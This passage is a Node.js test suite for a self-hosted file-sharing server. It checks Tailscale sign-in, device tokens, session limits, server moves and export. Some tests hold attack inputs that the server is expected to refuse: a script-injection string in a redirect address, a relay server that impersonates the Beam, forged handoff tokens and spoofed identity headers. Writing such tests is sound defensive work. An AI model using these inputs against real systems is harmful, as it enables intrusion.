    fs.writeFileSync(path.join(s.dist, 'beam.apk'), 'PK2');
    fs.writeFileSync(path.join(s.dist, 'beam.apk.json'), '{"version":"9.9","versionCode":99}');
    const e = await ev.wait('app-update', d => d.android?.versionCode === 99, 10000);
    assert.equal(e.data.android.size, 3);
    ev.close();
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- B1 settings

test('B1: settings: read, validated changes, env locks, learned public address', async () => {
  const s = await startServer('settings', 8791, { env: { BEAM_MAX_ITEMS: '400' } });
  try {
    const K = s.key;
    const h = app(K, 'setdev00001');
    const ev = await openEvents(s.port, h);
    let r = await s.req('GET', '/api/settings', { headers: h });
    assert.equal(r.json.maxItems, 400);
    assert.deepEqual(r.json.locked, ['maxItems']);
    r = await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ retentionDays: 30 }) });
    assert.equal(r.json.retentionDays, 30);
    await ev.wait('settings', d => d.retentionDays === 30);
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ retentionDays: -1 }) })).status, 400);
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ maxItems: 10 }) })).status, 409);
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ movedTo: 'https://x' }) })).status, 400);
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ nope: 1 }) })).status, 400);
    await s.req('GET', '/api/me', { headers: { ...h, ...viaServe('100.64.9.1') } });
    r = await s.req('GET', '/api/settings', { headers: h });
    assert.equal(r.json.publicUrl, 'https://beam.tail1234.ts.net');
    assert.equal(r.json.publicUrlLearned, true);
    assert.ok((await s.req('GET', '/api/info', { headers: h })).json.urls.includes('https://beam.tail1234.ts.net'));
    ev.close();
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- B2 Tailscale sign-in

test('B2: Tailscale identity sign-in: first owner, learned owners, checks and refusals', async () => {
  const ts = await fakeTailscale({ whois: {
    '100.64.30.30': { login: 'alice@example.com', node: 'alice-laptop' },
    '100.64.30.31': { login: 'alice@example.com', node: 'alice-phone' },
    '100.64.30.40': { login: 'mallory@example.com', node: 'mallory' },
    '100.64.30.50': { login: 'bob@example.com', node: 'bob' },
    '100.64.30.60': { login: 'jürgen@example.com', node: 'j' },
  } });
  const s = await startServer('tsid', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    // a brand-new Beam: the first Tailscale account to sign in becomes the owner
    let r = await post(s, '/api/autopair', { client: 'app', name: 'Alice laptop', platform: 'windows' }, viaServe('100.64.30.30', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.via, 'tailscale');
    const aliceKey = r.json.key;
    assert.ok(aliceKey.startsWith('bt_'));
    assert.equal((await s.req('GET', '/api/me', { headers: app(aliceKey, r.json.you) })).status, 200);
    // (1.25) that first device of a new Beam is trusted; the others Tailscale signs in aren't
    r = await post(s, '/api/autopair', { client: 'app', name: 'Alice tablet', platform: 'android' }, viaServe('100.64.30.31', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const aliceAuto = r.json.key;
    // another of Alice's devices, a browser this time
    r = await s.req('POST', '/api/autopair', { headers: { ...viaServe('100.64.30.31', 'alice@example.com'), ...sameOrigin, Cookie: 'beam_device_id=alicephone1' } });
    assert.equal(r.status, 200);
    assert.ok(cookieValue(r).startsWith('bt_'));
    // someone else's account
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.40', 'mallory@example.com'));
    assert.equal(r.json.reason, 'not-owner');
    // headers that tailscaled would never send are rejected
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.40', 'alice@example.com'));
    assert.equal(r.json.reason, 'whois-mismatch');
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.30', 'alice@example.com', { 'Tailscale-Funnel-Request': '?1' }));
    assert.equal(r.status, 403, 'never through Funnel');
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('192.168.1.5', 'alice@example.com'));
    assert.equal(r.status, 403, 'only from Tailscale addresses');
    // (1.7.3, S-09) Bob uses the key through tailscale serve: on a Beam that has an owner he's only noted, never
    // learned, so his machines can't sign themselves in until an owner allows him (from a sign-in made on purpose)
    const settingsNow = async () => (await s.req('GET', '/api/settings', { headers: app(aliceKey, 'x') })).json;
    const owners = async () => (await settingsNow()).tailscaleOwners;
    const K = s.key;
    await s.req('GET', '/api/me', { headers: { ...app(K, 'bobdevice01', 'Bob'), ...viaServe('100.64.30.50', 'bob@example.com') } });
    await waitFor(async () => (await settingsNow()).tailscaleSeen?.some(a => a.login === 'bob@example.com' && a.devices.includes('Bob')));
    assert.ok(!(await owners()).includes('bob@example.com'), 'not learned by being seen');
    r = await post(s, '/api/autopair', { client: 'app', name: 'Bob phone' }, viaServe('100.64.30.50', 'bob@example.com'));
    assert.equal(r.json.reason, 'not-owner');
    r = await s.req('PATCH', '/api/settings', { headers: json(app(aliceAuto, 'x')), body: JSON.stringify({ allowOwner: 'bob@example.com' }) });
    assert.deepEqual([r.status, r.json.reason], [403, 'sign-in'], 'not from a sign-in Tailscale made by itself');
    r = await s.req('PATCH', '/api/settings', { headers: json(app(K, 'x')), body: JSON.stringify({ allowOwner: 'Bob@Example.com' }) });
    assert.equal(r.status, 200, r.body);
    assert.ok(r.json.tailscaleOwners.includes('bob@example.com') && !r.json.tailscaleSeen.length, 'allowed');
    r = await post(s, '/api/autopair', { client: 'app', name: 'Bob phone' }, viaServe('100.64.30.50', 'bob@example.com'));
    assert.equal(r.status, 200);
    const bobPhone = r.json.you;
    r = await s.req('PATCH', '/api/settings', { headers: json(app(aliceKey, 'x')), body: JSON.stringify({ removeOwner: 'bob@example.com' }) });
    assert.ok(r.status === 200 && !r.json.tailscaleOwners.includes('bob@example.com'), 'any sign-in can take one away');
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.50', 'bob@example.com'));
    assert.equal(r.json.reason, 'not-owner');
    assert.equal((await s.req('DELETE', '/api/devices/bobdevice01', { headers: app(aliceKey, 'x') })).status, 204);
    assert.equal((await s.req('DELETE', `/api/devices/${bobPhone}`, { headers: app(aliceKey, 'x') })).status, 204);
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.50', 'bob@example.com'));
    assert.equal(r.json.reason, 'blocked', 'his machine was blocked when its device was removed');
    // RFC 2047 names (a list of owners is set from a sign-in made on purpose)
    r = await s.req('PATCH', '/api/settings', { headers: json(app(aliceAuto, 'x')), body: JSON.stringify({ tailscaleOwners: ['alice@example.com'] }) });
    assert.equal(r.status, 403);
    await s.req('PATCH', '/api/settings', { headers: json(app(K, 'x')), body: JSON.stringify({ tailscaleOwners: ['alice@example.com', 'jürgen@example.com'] }) });
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.60', '=?utf-8?q?j=C3=BCrgen@example.com?='));
    assert.equal(r.status, 200, r.body);
    // turned off
    await s.req('PATCH', '/api/settings', { headers: json(app(aliceKey, 'x')), body: JSON.stringify({ tailscaleSignIn: false }) });
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.30.30', 'alice@example.com'));
    assert.equal(r.json.reason, 'disabled');
  } finally { await s.stop(); await ts.close(); }
});

test('1.7.3: a Beam with no owner learns one only from a sign-in made on purpose; other accounts are only noted (S-09)', async () => {
  const ts = await fakeTailscale({ whois: {
    '100.64.31.1': { login: 'bob@example.com', node: 'bob-pc' },
    '100.64.31.2': { login: 'carol@example.com', node: 'carol-pc' },
  } });
  const s = await startServer('tslearn', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    const K = s.key;
    assert.equal((await s.req('GET', '/api/me', { headers: app(K, 'lanpc000001', 'LAN PC') })).status, 200, 'a device without Tailscale first');
    const settingsNow = async () => (await s.req('GET', '/api/settings', { headers: app(K, 'lanpc000001') })).json;
    // Bob uses the key through serve: the Beam has no owner yet, so he becomes it
    await s.req('GET', '/api/me', { headers: { ...app(K, 'bobdevice01', 'Bob PC'), ...viaServe('100.64.31.1', 'bob@example.com') } });
    await waitFor(async () => (await settingsNow()).tailscaleOwners.includes('bob@example.com'));
    // Carol does the same afterwards: only noted
    await s.req('GET', '/api/me', { headers: { ...app(K, 'caroldev001', 'Carol PC'), ...viaServe('100.64.31.2', 'carol@example.com') } });
    await waitFor(async () => (await settingsNow()).tailscaleSeen.some(a => a.login === 'carol@example.com'));
    assert.deepEqual((await settingsNow()).tailscaleOwners, ['bob@example.com']);
    // a learned owner goes with the device he was learned from; a note goes with its devices
    assert.equal((await s.req('DELETE', '/api/devices/bobdevice01', { headers: app(K, 'lanpc000001') })).status, 204);
    assert.equal((await s.req('DELETE', '/api/devices/caroldev001', { headers: app(K, 'lanpc000001') })).status, 204);
    const after = await settingsNow();
    assert.deepEqual([after.tailscaleOwners, after.tailscaleSeen], [[], []]);
  } finally { await s.stop(); await ts.close(); }
});

test('B2: a removed device can’t sign straight back in with Tailscale; unblock, and sign-out-others', async () => {
  const ts = await fakeTailscale({ whois: {
    '100.64.40.1': { login: 'alice@example.com', node: 'alice-desk' },
    '100.64.40.2': { login: 'alice@example.com', node: 'alice-phone' },
    '100.64.40.3': { login: 'alice@example.com', node: 'alice-tablet' },
  } });
  const s = await startServer('tsblock', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    const pair = ip => post(s, '/api/autopair', { client: 'app', name: ip }, viaServe(ip, 'alice@example.com'));
    const desk = (await pair('100.64.40.1')).json;
    const phone = (await pair('100.64.40.2')).json;
    const tablet = (await pair('100.64.40.3')).json;
    const asDesk = { ...app(desk.key, desk.you), ...viaServe('100.64.40.1', 'alice@example.com') };
    await post(s, '/api/password', { password: 'long password' }, asDesk);
    assert.equal((await s.req('DELETE', `/api/devices/${phone.you}`, { headers: asDesk })).status, 204);
    let r = await pair('100.64.40.2');
    assert.equal(r.status, 403);
    assert.equal(r.json.reason, 'blocked');
    r = await post(s, '/api/login', { secret: 'long password', client: 'app' }, from('100.64.40.2'));
    assert.equal(r.status, 200, 'the password still works for a removed device');
    let settings = (await s.req('GET', '/api/settings', { headers: asDesk })).json;
    assert.equal(settings.blockedNodes.length, 1);
    assert.equal(settings.blockedNodes[0].name, 'alice-phone');
    r = await s.req('PATCH', '/api/settings', { headers: json(asDesk), body: JSON.stringify({ unblockNode: settings.blockedNodes[0].node }) });
    assert.equal(r.json.blockedNodes.length, 0);
    assert.equal((await pair('100.64.40.2')).status, 200, 'unblocked');
    // "my phone was stolen": everyone else out, their machines blocked, Tailscale sign-in off
    r = await post(s, '/api/security/sign-out-others', { disableTailscaleSignIn: true }, asDesk);
    assert.equal(r.status, 200);
    assert.equal(r.json.tailscaleSignIn, false);
    settings = (await s.req('GET', '/api/settings', { headers: { ...app(r.json.key, desk.you), ...viaServe('100.64.40.1', 'alice@example.com') } })).json;
    assert.deepEqual(settings.blockedNodes.map(b => b.name).sort(), ['alice-phone', 'alice-tablet'], 'the caller’s own machine is never blocked');
    assert.equal((await s.req('GET', '/api/me', { headers: app(tablet.key, tablet.you) })).status, 401);
  } finally { await s.stop(); await ts.close(); }
});

// ---------------------------------------------------------------- B3 tokens

test('B3: device tokens: every sign-in path, migration from the master key, revocation, proofs', async () => {
  const s = await startServer('tokens', 8791);
  try {
    const K = s.key;
    const admin = app(K, 'adminapp001', 'Admin');
    let r = await s.req('GET', '/api/me', { headers: admin });
    const migration = r.headers['x-beam-token'];
    assert.ok(migration?.startsWith('bt_'));
    r = await s.req('GET', '/api/me', { headers: admin });
    assert.equal(r.headers['x-beam-token'], migration, 'the same token every time');
    assert.equal((await s.req('GET', '/api/me', { headers: app(migration, 'whatever01') })).json.you, 'adminapp001', 'a token speaks for its own device');
    r = await s.req('GET', '/api/me', { headers: cookie(K, 'oldbrowser1', { 'X-Beam-Platform': 'web' }) });
    assert.ok(cookieValue(r).startsWith('bt_'), 'browsers with the master key cookie get their own token');
    // password (app) and login request
    await post(s, '/api/password', { password: 'password one' }, admin);
    r = await post(s, '/api/login', { secret: 'password one', client: 'app', deviceId: 'appviapw001' }, from('100.64.1.1'));
    assert.ok(r.json.key.startsWith('bt_') && r.json.key !== K);
    const lr = (await post(s, '/api/login-requests', { name: 'Tablet', platform: 'android', deviceId: 'tablet00001' }, from('100.64.1.2'))).json;
    await post(s, '/api/login-requests/approve', { code: lr.code }, admin);
    r = await s.req('GET', `/api/login-requests/${lr.id}`, { headers: { 'X-Beam-Login-Secret': lr.secret } });
    const tablet = r.json.key;
    assert.ok(tablet.startsWith('bt_'));
    assert.equal((await s.req('GET', `/api/login-requests/${lr.id}`, { headers: { 'X-Beam-Login-Secret': lr.secret } })).status, 404, 'handed out once');
    // pairing token used directly by an app becomes its token
    const pair = (await s.req('GET', '/api/pair', { headers: admin })).json;
    assert.ok(pair.key.startsWith('bp_') && pair.expiresAt > Date.now());
    assert.equal((await s.req('GET', '/api/me', { headers: app(pair.key, 'pairedapp01', 'Paired') })).status, 200);
    assert.equal((await s.req('GET', '/api/me', { headers: app(pair.key, 'pairedapp01', 'Paired') })).status, 200);
    // tokens.json holds hashes only, with reserved user/role
    const store = fs.readFileSync(path.join(s.data, 'tokens.json'), 'utf8');
    assert.ok(!store.includes(tablet) && !store.includes(migration) && !store.includes(K));
    const records = Object.values(JSON.parse(store).tokens);
    assert.ok(records.every(t => t.user === 'owner' && t.role === 'owner'));
    // revoke one device
    const tabletEvents = await openEvents(s.port, app(tablet, 'tablet00001', 'Tablet', 'android'));
    await tabletEvents.wait('hello');
    assert.equal((await s.req('DELETE', '/api/devices/tablet00001', { headers: admin })).status, 204);
    await waitFor(() => tabletEvents.closed);
    assert.equal((await s.req('GET', '/api/me', { headers: app(tablet, 'tablet00001') })).status, 401);
    // proofs for moves and discovery
    const nonce = 'nonce-12345678';
    const h1 = crypto.createHash('sha256').update(K).digest();
    const tid = crypto.createHash('sha256').update(h1).digest('hex').slice(0, 16);
    const hello = (await s.req('GET', `/api/hello?nonce=${nonce}&tid=${tid}`)).json;
    assert.equal(hello.proof, crypto.createHmac('sha256', h1).update(`${hello.serverId}:${nonce}`).digest('hex'));
    const h2 = crypto.createHash('sha256').update(migration).digest();
    const tid2 = crypto.createHash('sha256').update(h2).digest('hex').slice(0, 16);
    assert.equal((await s.req('GET', `/api/hello?nonce=${nonce}&tid=${tid2}`)).json.proof, crypto.createHmac('sha256', h2).update(`${hello.serverId}:${nonce}`).digest('hex'));
    assert.equal((await s.req('GET', `/api/hello?nonce=${nonce}&tid=0000000000000000`)).json.proof, undefined);
    // sign out everything else
    const phoneKey = (await post(s, '/api/login', { secret: 'password one', client: 'app', deviceId: 'phone000009' }, from('100.64.1.3'))).json.key;
    r = await s.req('POST', '/api/security/sign-out-others', { headers: app(migration, 'adminapp001') });
    assert.equal(r.status, 200);
    const fresh = r.json.key;
    assert.equal((await s.req('GET', '/api/me', { headers: app(K, 'adminapp001') })).status, 401, 'the old master key is gone');
    assert.equal((await s.req('GET', '/api/me', { headers: app(phoneKey, 'phone000009') })).status, 401);
    assert.equal((await s.req('GET', '/api/me', { headers: app(migration, 'adminapp001') })).status, 401);
    assert.equal((await s.req('GET', '/api/me', { headers: app(fresh, 'adminapp001') })).status, 200);
    assert.notEqual(s.key, K, 'data/key was rotated');
  } finally { await s.stop(); }
});

test('C6: session sign-ins end with the browser and after 12 h idle; their devices are forgotten', async () => {
  let s = await startServer('session', 8791);
  const K = s.key;
  try {
    await post(s, '/api/password', { password: 'session pass' }, app(K, 'sessadmin01'));
    const r = await post(s, '/api/login', { secret: 'session pass', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=borrowed001' });
    assert.equal(r.status, 204);
    const setCookie = [].concat(r.headers['set-cookie']).join('');
    assert.doesNotMatch(setCookie, /Max-Age/, 'a session cookie');
    await s.req('GET', '/api/me', { headers: cookie(cookieValue(r), 'borrowed001', { 'X-Beam-Platform': 'web', 'X-Beam-Device': 'Library PC' }) });
    const devs = (await s.req('GET', '/api/devices', { headers: app(K, 'sessadmin01') })).json.devices;
    assert.equal(devs.find(d => d.id === 'borrowed001').temporary, true);
    // (audit 2026-10-11 S-2) Nothing that outlasts the session: no pairing link, no approving, no letting more in.
    const borrowed = cookie(cookieValue(r), 'borrowed001', { ...sameOrigin, 'X-Beam-Platform': 'web' });
    let x = await s.req('GET', '/api/pair', { headers: borrowed });
    assert.deepEqual([x.status, x.json.reason], [403, 'temporary'], 'no pairing link');
    const asked = (await post(s, '/api/login-requests', { name: 'Someone' }, from('100.64.70.70'))).json;
    x = await post(s, '/api/login-requests/approve', { code: asked.code }, borrowed);
    assert.deepEqual([x.status, x.json.reason], [403, 'temporary'], 'no approving');
    x = await s.req('PATCH', '/api/settings', { headers: json(borrowed), body: JSON.stringify({ tailscaleSignIn: true }) });
    assert.deepEqual([x.status, x.json.reason], [403, 'temporary'], 'no letting more in');
    x = await post(s, '/api/login-requests/deny', { code: asked.code }, borrowed);
    assert.deepEqual([x.status, x.json.reason], [403, 'temporary'], 'no turning one down either (2026-11-05)');
    assert.equal((await s.req('GET', '/api/pair', { headers: app(K, 'sessadmin01') })).status, 200, 'a device signed in for good still can');
    // (1.34.1, the 2026-11-14 audit, finding 1) Its token traded for another (as an app's page signs in) stays for this
    // session only: never a lasting one (which would also keep this device after the session; see below).
    x = await post(s, '/api/login', { secret: cookieValue(r), client: 'app' }, { ...sameOrigin, Cookie: 'beam_device_id=borrowed001' });
    assert.equal(x.status, 200, x.body);
    const traded = { Authorization: `Bearer ${x.json.key}`, 'X-Beam-Device-Id': 'borrowed001', 'X-Beam-Platform': 'web' };
    assert.equal((await s.req('GET', '/api/logs', { headers: borrowed })).status, 403);
    assert.equal((await s.req('GET', '/api/logs', { headers: traded })).status, 403, 'the traded one is for this session only too');
    x = await post(s, '/api/login', { secret: x.json.key, client: 'app', remember: true }, sameOrigin);
    assert.equal((await s.req('GET', '/api/logs', { headers: { ...traded, Authorization: `Bearer ${x.json.key}` } })).status, 403, 'even when asked to remember it');
    await sleep(500); // let devices.json be written (the test kills the server hard)
  } finally { await s.stop(); }
  const file = path.join(s.data, 'tokens.json');
  const store = JSON.parse(fs.readFileSync(file, 'utf8'));
  for (const t of Object.values(store.tokens)) if (t.session) t.lastUsed = Date.now() - 13 * 3600e3;
  fs.writeFileSync(file, JSON.stringify(store));
  s = await startServer('session', 8791, { keep: true });
  try {
    const devs = (await s.req('GET', '/api/devices', { headers: app(K, 'sessadmin01') })).json.devices;
    assert.equal(devs.find(d => d.id === 'borrowed001'), undefined);
    assert.match(s.out, /Forgot the temporary device "Library PC"/);
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- B4 moving

function copyDir(src, dest) {
  fs.mkdirSync(dest, { recursive: true });
  for (const entry of fs.readdirSync(src, { withFileTypes: true })) {
    // (the server may be running: its half-written .tmp files are renamed away at any moment, and aren't state)
    if (entry.name === 'logs' || entry.name === 'server.pid' || entry.name.endsWith('.tmp')) continue;
    const a = path.join(src, entry.name);
    const b = path.join(dest, entry.name);
    entry.isDirectory() ? copyDir(a, b) : fs.copyFileSync(a, b);
  }
}

test('B4: moving: verified target, 410 + moved event, handoff for signed-in browsers, undo', async () => {
  const old = await startServer('move-old', 8792);
  let neu;
  const other = await startServer('move-other', 8796);
  try {
    const K = old.key;
    const h = app(K, 'movedev0001', 'Mover');
    await sendText(old, h, 'before the move');
    // (1.25: before the copy, so the new server knows these browsers and their sign-ins)
    const b9 = from('100.64.70.9'); // (each browser on a machine of its own: from 127.0.0.1 it would join the app)
    const b10 = from('100.64.70.10');
    const login = await post(old, '/api/login', { secret: K }, { ...sameOrigin, Cookie: 'beam_device_id=browser0009', ...b9 });
    const browserCookie = cookieValue(login);
    const brief = cookieValue(await post(old, '/api/login', { secret: K, remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=browser0010', ...b10 }));
    await sleep(300);
    fs.rmSync(path.join(TMP, 'move-new'), { recursive: true, force: true });
    copyDir(old.data, path.join(TMP, 'move-new', 'data'));
    neu = await startServer('move-new', 8793, { keep: true });
    let r = await post(old, '/api/move', { to: `http://127.0.0.1:${other.port}` }, h);
    assert.equal(r.status, 409, 'a different Beam');
    assert.match(r.json.error, /different Beam/);
    r = await post(old, '/api/move', { to: 'http://127.0.0.1:8799' }, h);
    assert.equal(r.status, 409, 'nobody there');
    const ev = await openEvents(old.port, app(K, 'listener001', 'L', 'android'));
    await ev.wait('hello');
    r = await post(old, '/api/move', { to: `http://127.0.0.1:${neu.port}` }, h);
    assert.equal(r.status, 200, r.body);
    await ev.wait('moved', d => d.movedTo === `http://127.0.0.1:${neu.port}`);
    r = await old.req('GET', '/api/items', { headers: h });
    assert.equal(r.status, 410);
    assert.equal(r.json.movedTo, `http://127.0.0.1:${neu.port}`);
    assert.equal((await old.req('GET', '/api/hello')).json.movedTo, `http://127.0.0.1:${neu.port}`);
    // browsers
    r = await old.req('GET', '/', { headers: { Cookie: `beam_key=${browserCookie}` } });
    assert.match(r.headers['content-security-policy'], /script-src 'self'/);
    const handoff = /name="beam-handoff" content="([^"]+)"/.exec(r.body)?.[1];
    assert.ok(handoff, 'signed-in browsers get a handoff');
    assert.match(r.body, /<script src="moved\.js">/); // relative, so it also works under a path prefix
    assert.equal((await old.req('GET', '/moved.js')).status, 200);
    r = await old.req('GET', '/');
    assert.doesNotMatch(r.body, /beam-handoff/, 'strangers do not');
    r = await post(neu, '/api/login', { handoff: handoff.replace(/&#(\d+);/g, (_, c) => String.fromCharCode(c)) }, { ...sameOrigin, Cookie: 'beam_device_id=browser0009', ...b9 });
    assert.equal(r.status, 204, r.body);
    assert.ok(cookieValue(r).startsWith('bt_'));
    const meOn = async (c, id, at) => (await neu.req('GET', '/api/me', { headers: { Cookie: `beam_key=${c}; beam_device_id=${id}`, ...sameOrigin, ...at } })).json;
    let me = await meOn(cookieValue(r), 'browser0009', b9);
    assert.deepEqual([me.you, me.auth.trusted, me.auth.session], ['browser0009', true, undefined], '(1.25) the same device, as trusted as its sign-in was');
    r = await post(neu, '/api/login', { handoff }, sameOrigin);
    assert.equal(r.status, 403, 'a handoff works once');
    // A session-only sign-in's handoff signs in for the session only.
    const handoffOf = page => /name="beam-handoff" content="([^"]+)"/.exec(page)?.[1].replace(/&#(\d+);/g, (_, c) => String.fromCharCode(c));
    r = await post(neu, '/api/login', { handoff: handoffOf((await old.req('GET', '/', { headers: { Cookie: `beam_key=${brief}` } })).body) }, { ...sameOrigin, Cookie: 'beam_device_id=browser0010', ...b10 });
    assert.equal(r.status, 204, r.body);
    assert.doesNotMatch([].concat(r.headers['set-cookie']).join(';'), /Max-Age|Expires/i, 'a session cookie');
    me = await meOn(cookieValue(r), 'browser0010', b10);
    assert.deepEqual([me.you, me.auth.trusted, me.auth.session], ['browser0010', true, true]);
    // One from a server before 1.25 still works, as not trusted: it can't take the trusted browser's id.
    const exp = Date.now() + 5 * 60e3;
    const legacy = `${exp}.${crypto.createHmac('sha256', K).update(`handoff:${exp}`).digest('base64url')}`;
    r = await post(neu, '/api/login', { handoff: legacy }, { ...sameOrigin, Cookie: 'beam_device_id=browser0009', ...b9 });
    assert.equal(r.status, 204, r.body);
    me = await meOn(cookieValue(r), 'browser0009', b9);
    assert.equal(me.auth.trusted, false);
    assert.notEqual(me.you, 'browser0009');
    const forged = `${exp}.tl.${crypto.createHmac('sha256', K).update(`handoff:${exp}:ul`).digest('base64url')}`;
    assert.equal((await post(neu, '/api/login', { handoff: forged }, sameOrigin)).status, 403, 'its kind is in the HMAC');
    assert.equal((await neu.req('GET', '/api/items', { headers: h })).json.items[0].text, 'before the move');
    // undo with the master key, from the command line
    const undo = await runNode(['moved-to', '--clear'], serverEnv(8792, old.dir));
    assert.equal(undo.code, 0, undo.out);
    assert.equal((await old.req('GET', '/api/items', { headers: h })).status, 200);
    const force = await runNode(['moved-to', 'https://nowhere.example', '--force'], serverEnv(8792, old.dir));
    assert.equal(force.code, 0, force.out);
    assert.equal((await old.req('GET', '/api/items', { headers: h })).status, 410);
    ev.close();
  } finally { await old.stop(); await neu?.stop(); await other.stop(); }
});

test('B4b: a stranger can’t pass the move check by relaying it to this Beam; no proofs once moved (1.6.2)', async () => {
  const old = await startServer('relay-old', 8792);
  // The stranger answers /api/hello by asking the real Beam (same nonce and tid) and changing only its instance id.
  const relay = http.createServer((req, res) => {
    http.get({ host: '127.0.0.1', port: 8792, path: req.url, agent: false }, up => {
      let body = '';
      up.on('data', d => { body += d; });
      up.on('end', () => {
        const json = JSON.parse(body);
        json.instance = 'f'.repeat(16);
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify(json));
      });
    }).on('error', () => res.destroy());
  });
  await new Promise(r => relay.listen(8797, '127.0.0.1', r));
  let neu;
  try {
    const K = old.key;
    const h = app(K, 'relaydev001', 'Mover');
    const tid = crypto.createHash('sha256').update(crypto.createHash('sha256').update(K).digest()).digest('hex').slice(0, 16);
    assert.ok((await old.req('GET', `/api/hello?nonce=abcdefgh12&tid=${tid}`)).json.proof, 'proofs for callers’ own nonces, as before');
    const r = await post(old, '/api/move', { to: 'http://127.0.0.1:8797' }, h);
    assert.equal(r.status, 409, `the relayed check fails: ${r.body}`);
    assert.match(r.json.error, /doesn.t hold this Beam.s key/);
    assert.equal((await old.req('GET', '/api/items', { headers: h })).status, 200, 'not moved');
    // A real move; after it this Beam proves nothing to anyone (a stranger's address can't borrow its proofs).
    fs.rmSync(path.join(TMP, 'relay-new'), { recursive: true, force: true });
    copyDir(old.data, path.join(TMP, 'relay-new', 'data'));
    neu = await startServer('relay-new', 8793, { keep: true });
    assert.equal((await post(old, '/api/move', { to: `http://127.0.0.1:${neu.port}` }, h)).status, 200);
    const after = (await old.req('GET', `/api/hello?nonce=abcdefgh13&tid=${tid}`)).json;
    assert.ok(after.movedTo && !after.proof, `moved: no proof (${JSON.stringify(after)})`);
    assert.ok((await neu.req('GET', `/api/hello?nonce=abcdefgh14&tid=${tid}`)).json.proof, 'the new server proves it');
  } finally { await old.stop(); await neu?.stop(); await new Promise(r => relay.close(r)); }
});

test('B4: a Beam in a userspace-Tailscale container reaches tailnet addresses through BEAM_TAILNET_PROXY', async () => {
  // A stand-in for tailscaled's outbound HTTP proxy: 100.64.77.1:<port> is this machine.
  const seen = [];
  const proxy = http.createServer((req, res) => {
    const target = new URL(req.url);
    seen.push(target.host);
    const upstream = http.request({ host: '127.0.0.1', port: target.port, method: req.method, path: target.pathname + target.search, headers: req.headers }, up => {
      res.writeHead(up.statusCode, up.headers);
      up.pipe(res);
    });
    req.pipe(upstream);
  });
  await new Promise(r => proxy.listen(8797, '127.0.0.1', r));
  const old = await startServer('proxy-old', 8792, { env: { BEAM_TAILNET_PROXY: 'http://127.0.0.1:8797' } });
  let neu;
  try {
    const h = app(old.key, 'proxymove01');
    await sendText(old, h, 'x');
    await sleep(300);
    fs.rmSync(path.join(TMP, 'proxy-new'), { recursive: true, force: true });
    copyDir(old.data, path.join(TMP, 'proxy-new', 'data'));
    neu = await startServer('proxy-new', 8793, { keep: true });
    const r = await post(old, '/api/move', { to: 'http://100.64.77.1:8793' }, h);
    assert.equal(r.status, 200, r.body);
    assert.ok(seen.includes('100.64.77.1:8793'), 'went through the proxy');
  } finally { await old.stop(); await neu?.stop(); await new Promise(r => proxy.close(r)); }
});

test('A17: the moved page escapes the address', async () => {
  const s = await startServer('moved-escape', 8791, { env: { BEAM_MOVED_TO: 'https://x.example/"><script>alert(1)</script>' } });
  try {
    const r = await s.req('GET', '/');
    assert.doesNotMatch(r.body, /<script>alert/);
    assert.match(r.headers['content-security-policy'], /default-src 'none'/);
    assert.equal((await s.req('GET', '/app.js')).status, 410, 'old scripts are not replaced by the page');
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- B5 export / import

test('B5: export and import round trip; import refuses a used data folder; tar sizes over 8 GiB', async () => {
  const s = await startServer('export', 8791);
  const K = s.key;
  const h = app(K, 'exportdev01', 'Exporter');
  let exported;
  try {
    await sendText(s, h, 'short');
    await sendText(s, h, 'z'.repeat(80_000));
    const f = await upload(s, h, 'pic.jpg', crypto.randomBytes(50_000));
    await s.req('PUT', `/api/items/${f.id}/thumb`, { headers: { ...h, 'Content-Type': 'image/jpeg' }, body: Buffer.concat([JPEG_HEAD, Buffer.from([1, 2, 3])]) });
    fs.writeFileSync(path.join(s.dist, 'Beam.exe'), 'MZ');
    fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), '{"version":"1.3.0"}');
    const r = await s.req('GET', '/api/admin/export', { headers: h, raw: true });
    assert.equal(r.status, 200);
    exported = r.body;
    const names = tarNames(exported);
    assert.equal(names[0], 'beam-export.json');
    assert.equal(names.at(-1), 'items.json');
    for (const n of ['key', 'server-id', 'tokens.json', `files/${f.id}`, `thumbs/${f.id}`, 'apps/Beam.exe', 'apps/Beam.exe.json']) assert.ok(names.includes(n), n);
    assert.ok(names.some(n => n.startsWith('texts/')));
    const tokenOnly = (await s.req('GET', '/api/me', { headers: h })).headers['x-beam-token'];
    assert.equal((await s.req('GET', '/api/admin/export', { headers: app(tokenOnly, 'exportdev01') })).status, 403, 'device tokens cannot export');
  } finally { await s.stop(); }
  const file = path.join(TMP, 'export.tar.gz');
  fs.writeFileSync(file, exported);
  const target = path.join(TMP, 'import');
  fs.rmSync(target, { recursive: true, force: true });
  let run = await runNode(['import', file], serverEnv(8792, target));
  assert.equal(run.code, 0, run.out);
  run = await runNode(['import', file], serverEnv(8792, target));
  assert.notEqual(run.code, 0, 'refuses a data folder that already holds a Beam');
  assert.match(run.out, /--force/);
